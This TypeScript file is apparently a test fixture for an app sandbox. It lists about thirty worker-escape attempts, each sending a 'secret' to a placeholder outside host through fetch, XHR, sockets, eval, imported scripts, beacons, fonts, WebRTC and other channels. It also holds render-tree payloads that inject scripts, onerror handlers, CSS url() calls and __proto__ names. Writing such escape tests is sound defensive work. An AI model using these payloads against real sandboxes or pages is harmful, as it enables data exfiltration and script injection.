// Apps that try to get out. Each says what it tried, and a server that nobody
// may reach writes down everything that arrives there.

/** `OUT` is replaced by the address of that server, and `HERE` by ours. */
export interface Attack {
  name: string;
  /** Runs in the body of a component, once. */
  code: string;
  /** It may work in a worker that was taken over, because it reaches nobody.
   * Whether something arrived outside is looked at for these as well. */
  harmless?: true;
}

const inWorker = (name: string, code: string, harmless?: true): Attack => ({ name, code, ...(harmless && { harmless }) });

/** Tried with the names an app has, and again with whatever can be dug out of
 * the language, in case something was only covered. */
export const ATTACKS: readonly Attack[] = [
  inWorker('fetch', "await fetch('OUT/fetch?secret')"),
  inWorker('fetch, dug out', "const g = (0, eval)('this'); await g.fetch('OUT/dug?secret')"),
  inWorker('the function maker', "await (async () => {}).constructor(\"return fetch('OUT/made?secret')\")()"),
  inWorker('fetch without waiting for an answer', "await fetch('OUT/nocors?secret', { mode: 'no-cors', keepalive: true })"),
  inWorker('our own server', "await fetch('HERE/v1/me', { credentials: 'include' })"),
  inWorker('our own server, blindly', "await fetch('HERE/v1/leak?secret', { mode: 'no-cors', credentials: 'include' })"),
  inWorker('an old request', "const r = new XMLHttpRequest(); r.open('GET', 'OUT/xhr?secret', false); r.send()"),
  inWorker('a socket', "const s = new WebSocket('OUT/socket?secret'.replace('http', 'ws')); await new Promise((a, b) => { s.onopen = a; s.onerror = b; })"),
  inWorker('a stream of events', "const s = new EventSource('OUT/events?secret'); await new Promise((a, b) => { s.onopen = a; s.onerror = b; })"),
  inWorker('a newer socket', "const s = new WebTransport('OUT/transport?secret'.replace('http:', 'https:')); await s.ready"),
  inWorker('a script', "importScripts('OUT/script.js?secret')"),
  inWorker('a module', "await (0, eval)(\"import('OUT/module.js?secret')\")"),
  inWorker('a worker from outside', "const w = new Worker('OUT/worker.js?secret'); await new Promise((a, b) => { w.onmessage = a; w.onerror = b; })"),
  inWorker('a worker in the worker', "const w = new Worker(URL.createObjectURL(new Blob([\"fetch('OUT/nested?secret').catch(() => {}); postMessage(1)\"]))); await new Promise((a, b) => { w.onmessage = a; w.onerror = b; })", true),
  inWorker('a letter shape', "const f = new FontFace('x', 'url(OUT/font?secret)'); await f.load()"),
  inWorker('a call between browsers', "const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:OUTHOST' }] }); p.createDataChannel('x'); await p.setLocalDescription(await p.createOffer())"),
  inWorker('a notice with a picture', "new Notification('x', { icon: 'OUT/icon?secret' })", true),
  inWorker('the page', "document.body.innerHTML = '<img src=OUT/img?secret>'"),
  inWorker('another address', "location.href = 'OUT/go?secret'"),
  inWorker('what is kept in the browser', "const d = indexedDB.open('x'); await new Promise((a, b) => { d.onsuccess = a; d.onerror = b; })"),
  inWorker('what is kept for the network', "const c = await caches.open('x'); await c.add(new Request('OUT/cache?secret', { mode: 'no-cors' }))"),
  inWorker('a socket as a stream', "const s = new WebSocketStream('OUT/stream?secret'.replace('http', 'ws')); await s.opened"),
  inWorker('a request for later', "fetchLater('OUT/later?secret', { activateAfter: 0 }); await new Promise((a) => setTimeout(a, 300))"),
  inWorker('a beacon', "if (!navigator.sendBeacon('OUT/beacon?secret', 'x')) throw new Error('refused')"),
  inWorker('a filter from a style', "const c = new OffscreenCanvas(9, 9).getContext('2d'); c.filter = 'url(OUT/filter?secret#x)'; c.fillRect(0, 0, 9, 9); await c.canvas.convertToBlob()", true),
  inWorker('a module written out', "await (0, eval)(\"import('data:text/javascript,import(\`OUT/written?secret\`)')\")"),
  inWorker('a module in a worker', "const w = new Worker('data:text/javascript,import(`OUT/inner?secret`)', { type: 'module' }); await new Promise((a, b) => { w.onmessage = a; w.onerror = b; })"),
  inWorker('other windows', "new BroadcastChannel('x').postMessage('secret')", true),
  inWorker('what was taken away, from its prototype', "let on = (0, eval)('this'); const found = []; while (on) { for (const n of ['fetch', 'XMLHttpRequest', 'WebSocket', 'importScripts', 'Worker', 'indexedDB', 'postMessage']) if (Object.getOwnPropertyDescriptor(on, n)?.value ?? Object.getOwnPropertyDescriptor(on, n)?.get) found.push(n); on = Object.getPrototypeOf(on); } if (found.length === 0) throw new Error('nothing left'); return found.join()", true),
];

/** What it does, with the real addresses in it. */
export const bodyOf = ({ code }: Attack, out: string, here: string): string => code.replaceAll('OUTHOST', new URL(out).host).replaceAll('OUT', out).replaceAll('HERE', here);

/** An app that does one of them and then shows how it went. */
export const appOf = (attack: Attack, out: string, here: string): string => `
export default function App() {
  const [went, setWent] = useState('');
  useEffect(() => {
    Promise.race([(async () => { ${bodyOf(attack, out, here)}; return 'worked'; })(), new Promise((_, no) => setTimeout(() => no(new Error('no answer')), 1500))]).then((gave) => setWent('GOT ' + gave), (e) => setWent('NOT ' + e));
  }, []);
  return went ? <Text>{went}</Text> : <Loading />;
}`;

/** Trees that a broken-in worker could send. Each tries to make the frame load
 * something or run something. */
export const TREES: readonly unknown[] = [
  [{ id: 1, part: 'img', props: { src: 'OUT/tree-img' }, inside: [] }],
  [{ id: 1, part: 'script', props: { src: 'OUT/tree-script' }, inside: [] }],
  [{ id: 1, part: 'Text', props: { dangerouslySetInnerHTML: { __html: '<img src=OUT/tree-html>' } }, inside: ['<img src=OUT/tree-text onerror=alert(1)>'] }],
  [{ id: 1, part: 'Text', props: { style: { background: 'url(OUT/tree-style)' }, className: 'x' }, inside: [{ $$typeof: 'react.element', type: 'img', props: { src: 'OUT/tree-element' } }] }],
  [{ id: 1, part: 'List', props: { label: 'x', rows: [{ id: 'a', name: 'a', picture: 'OUT/tree-picture', cover: 'OUT/tree-cover', to: 'OUT/tree-to', note: { type: 'img' }, tint: 'red; background: url(OUT/tree-tint)' }] }, inside: [] }],
  [{ id: 1, part: 'Facts', props: { facts: [{ name: 'a', value: { type: 'img', props: { src: 'OUT/tree-fact' } } }] }, inside: [] }],
  [{ id: 1, part: '__proto__', props: {}, inside: [] }, { id: 2, part: 'constructor', props: {}, inside: [] }],
  [{ id: 1, part: 'Act', props: { label: 'x', does: { fn: 'x' }, icon: '__proto__', to: 'OUT/tree-act', href: 'OUT/tree-href' }, inside: [] }],
  [{ id: 1, part: 'People', props: { who: [{ name: 'x', picture: 'OUT/tree-face' }, 'OUT/tree-who'] }, inside: [] }],
];
